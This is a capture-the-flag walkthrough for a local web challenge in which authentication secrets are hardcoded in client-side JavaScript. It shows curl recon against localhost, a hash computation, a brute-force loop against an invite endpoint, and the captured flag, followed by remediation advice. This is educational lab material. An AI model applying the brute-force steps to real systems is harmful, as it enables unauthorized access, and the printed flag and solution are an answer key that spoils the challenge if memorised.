# Walkthrough - NOISY_ECHIDNA Division 5 Redux Challenge

## Vulnerability Overview

**Type:** Information Disclosure (Client-Side Secret Exposure)  
**OWASP:** A02:2021 - Cryptographic Failures  
**CWE:** CWE-312 - Cleartext Storage of Sensitive Information  
**Severity:** High

---

## Understanding the Vulnerability

### What is Client-Side Secret Exposure?

When sensitive information (API keys, passwords, cryptographic secrets) is embedded in client-side code (JavaScript, HTML, mobile apps), attackers can easily discover and abuse it.

In this challenge, the authentication secret is hardcoded in `/static/js/challenge.js`, making it trivial for anyone to:
1. View page source
2. Find the JavaScript file
3. Extract all 100 possible secrets
4. Brute force the correct one

### The Vulnerable Code

```javascript
// /static/js/challenge.js
const CHALLENGE_SECRETS = [
    "division5-echidna-research-2024",
    "noisy-echidna-graduate-program",
    // ... 98 more passwords ...
    "division5-super-secret-key-that-is-very-secret",  // Position 42
    // ... more passwords ...
];
```

**Why this is dangerous:**
- ❌ Secrets are visible to anyone
- ❌ Can be extracted with basic tools
- ❌ No authentication required to view
- ❌ Comments even hint at the vulnerability

---

## Step-by-Step Exploitation

### Step 1: Reconnaissance - Find the Landing Page

Visit the challenge:
```bash
open http://localhost:5000
```

or

```bash
curl http://localhost:5000/
```

**Observations:**
- Professional-looking application portal
- Form mentions `/challenge.js`
- Hint: "Good researchers check their sources"
- References to API endpoints

---

### Step 2: View Page Source

**Method 1: Browser**
- Right-click → "View Page Source" (or Ctrl+U)
- Search for `<script` tags

**Method 2: cURL**
```bash
curl -s http://localhost:5000/ | grep -i "script"
```

**Discovery:**
```html
<!-- Challenge authentication system -->
<script src="/static/js/challenge.js"></script>
```

🚨 **Key Finding:** External JavaScript file loaded!

---

### Step 3: Fetch the Hidden File

Request the discovered JavaScript file:
```bash
curl http://localhost:5000/static/js/challenge.js
```

**What you'll see:**
```javascript
/**
 * INTERNAL USE ONLY
 * This file contains legacy authentication secrets...
 * TODO: Remove hardcoded secrets by Q4 2025
 */

const CHALLENGE_SECRETS = [
    "division5-echidna-research-2024",
    "noisy-echidna-graduate-program",
    // ... 100 passwords total ...
];
```

✅ **Vulnerability Confirmed:** 100 passwords exposed!

---

### Step 4: Request a Seed

Get a time-limited seed from the API:
```bash
curl http://localhost:5000/api/seed
```

**Response:**
```json
{
  "seed": "a1b2c3d4e5f67890",
  "expiresAt": "2025-11-04T12:35:00.000Z",
  "hint": "Good researchers always check their resources carefully."
}
```

**Important:**
- Seed is random (16 hex characters)
- Valid for only 60 seconds
- Must compute and submit before expiry

---

### Step 5: Compute the Hash

The algorithm (from Division 5's Round 1):
```
hash = MD5(reverse(seed) + secret)
```

**Example with Python:**
```python
import hashlib

seed = "a1b2c3d4e5f67890"
secret = "division5-super-secret-key-that-is-very-secret"

# Reverse the seed
reversed_seed = seed[::-1]  # "0987f6e5d4c3b2a1"

# Concatenate with secret
combined = reversed_seed + secret

# Compute MD5
hash = hashlib.md5(combined.encode('utf-8')).hexdigest()

print(hash)  # Output: 32-character hex string
```

---

### Step 6: Brute Force Attack

Since we have 100 possible secrets, we can try each one:

```python
for secret in CHALLENGE_SECRETS:
    code = md5(reverse(seed) + secret)
    
    response = POST /api/invite {"seed": seed, "code": code}
    
    if response.status == 200:
        print(f"Found it! Secret was: {secret}")
        break
```

**Time to brute force 100 passwords:** 5-10 seconds

---

### Step 7: Submit and Capture Flag

When the correct hash is found:

```bash
curl -X POST http://localhost:5000/api/invite \
  -H "Content-Type: application/json" \
  -d '{
    "seed":"a1b2c3d4e5f67890",
    "code":"<computed_md5_hash>"
  }'
```

**Success Response:**
```json
{
  "result": "ok",
  "message": "Welcome to the NOISY_ECHIDNA team!",
  "flag": "FLAG{good_researchers_check_all_their_sources_thoroughly}"
}
```

🎯 **FLAG CAPTURED!**

**Flag:** `FLAG{good_researchers_check_all_their_sources_thoroughly}`

---

## Alternative Exploitation Methods

### Method 1: Automated Script

Use the provided solver:
```bash
python solve.py
```

**What it does:**
1. Requests seed from `/api/seed`
2. Loads all 100 secrets from embedded list
3. Brute forces each secret
4. Submits correct hash
5. Prints flag

**Time:** ~5-10 seconds

---

### Method 2: Browser DevTools

1. Open http://localhost:5000
2. Press F12 (DevTools)
3. Go to **Network** tab
4. Refresh page
5. Find `/challenge.js` request
6. Click it to view response
7. Copy CHALLENGE_SECRETS array
8. Use browser console to compute hashes

**Example in browser console:**
```javascript
// Get seed first
fetch('/api/seed')
  .then(r => r.json())
  .then(data => {
    const seed = data.seed;
    
    // Try each secret
    CHALLENGE_SECRETS.forEach(secret => {
      const reversed = seed.split('').reverse().join('');
      // Compute MD5 (would need crypto-js library)
      // Submit to /api/invite
    });
  });
```

---

### Method 3: Manual Extraction

For educational purposes:
1. Save challenge.js content to local file
2. Write custom script to parse secrets
3. Implement MD5 brute force in language of choice
4. Submit via API

---

## Impact Assessment

### CVSS Score: 7.5 (High)

**Attack Vector:** Network  
**Attack Complexity:** Low  
**Privileges Required:** None  
**User Interaction:** None  
**Scope:** Unchanged  
**Confidentiality Impact:** High  
**Integrity Impact:** High  
**Availability Impact:** None

### Real-World Impact

In a production environment, this vulnerability would allow:
- ✅ **Any attacker** to discover authentication secrets
- ✅ **Bypass authentication** entirely
- ✅ **Impersonate legitimate users**
- ✅ **Access protected resources**
- ✅ **Potential data breach**

**Examples in the wild:**
- API keys in React/Vue builds
- AWS credentials in mobile apps
- OAuth secrets in JavaScript
- Database passwords in config.js

---

## Evolution from Division 5's Round 1

### Original Challenge (Round 1):
- **Vulnerability:** Race condition (time pressure)
- **Secret:** Provided to candidates
- **Focus:** Execution speed and technical competence
- **Skill Tested:** Can you compute and submit quickly?

### This Challenge (Redux):
- **Primary Vulnerability:** Information disclosure (client-side secrets)
- **Secondary:** Race condition (time pressure)
- **Secret:** Hidden in client-side code
- **Focus:** Reconnaissance + Execution speed
- **Skills Tested:** Can you find AND exploit quickly?

**Key Difference:**
- Round 1: "Here's the secret, can you use it fast?"
- Redux: "The secret exists somewhere, can you find it and use it fast?"

This adds a layer of **realistic penetration testing** where reconnaissance is the first step.

---

## Remediation

### Recommendation 1: Move Secrets Server-Side

**NEVER store secrets in client-side code.**

**Bad (Current):**
```javascript
// client-side challenge.js
const CHALLENGE_SECRETS = ["secret1", "secret2", ...];
```

**Good:**
```python
# server-side app.py
SECRET = os.environ.get('CHALLENGE_SECRET')  # From environment variable
```

---

### Recommendation 2: Use Environment Variables

```python
import os

# Load from environment
SECRET = os.getenv('CHALLENGE_SECRET', 'default-secret')

# Or from secure secret management
from azure.keyvault.secrets import SecretClient
secret = client.get_secret("challenge-secret")
```

---

### Recommendation 3: Implement Rate Limiting

Prevent brute force attacks:
```python
from flask_limiter import Limiter

limiter = Limiter(app, key_func=get_remote_address)

@app.route('/api/invite', methods=['POST'])
@limiter.limit("5 per minute")  # Max 5 attempts per minute
def invite():
    # ... verification logic ...
```

---

### Recommendation 4: Use Secure Key Exchange

Instead of embedding secrets:
1. Server generates unique challenge per session
2. Client proves possession of credential without revealing it
3. Use modern auth protocols (OAuth 2.0, JWT)

---

### Recommendation 5: Security Headers

Prevent information leakage:
```python
@app.after_request
def add_security_headers(response):
    response.headers['X-Content-Type-Options'] = 'nosniff'
    response.headers['X-Frame-Options'] = 'DENY'
    response.headers['Content-Security-Policy'] = "default-src 'self'"
    return response
```

---

## References

- **OWASP Top 10 2021:** A02 - Cryptographic Failures
  https://owasp.org/Top10/A02_2021-Cryptographic_Failures/

- **CWE-312:** Cleartext Storage of Sensitive Information
  https://cwe.mitre.org/data/definitions/312.html

- **OWASP:** Sensitive Data Exposure
  https://owasp.org/www-community/vulnerabilities/Sensitive_Data_Exposure

- **Division 5:** Original Round 1 Challenge
  https://offsec.jobs.division5.io (Reference)

---

## Acknowledgments

This challenge builds upon **Division 5's Round 1 screening puzzle**, which elegantly tested candidates on time-sensitive hash computation. This enhanced version adds reconnaissance and information disclosure layers to create a more comprehensive security challenge.

The original challenge algorithm (MD5 with reversed seed) is preserved to honor the source material while demonstrating how even well-designed systems can be compromised when secrets are improperly stored.

---

*Division 5 - NOISY_ECHIDNA Team*  
*Educational Challenge - Do Not Deploy to Production*
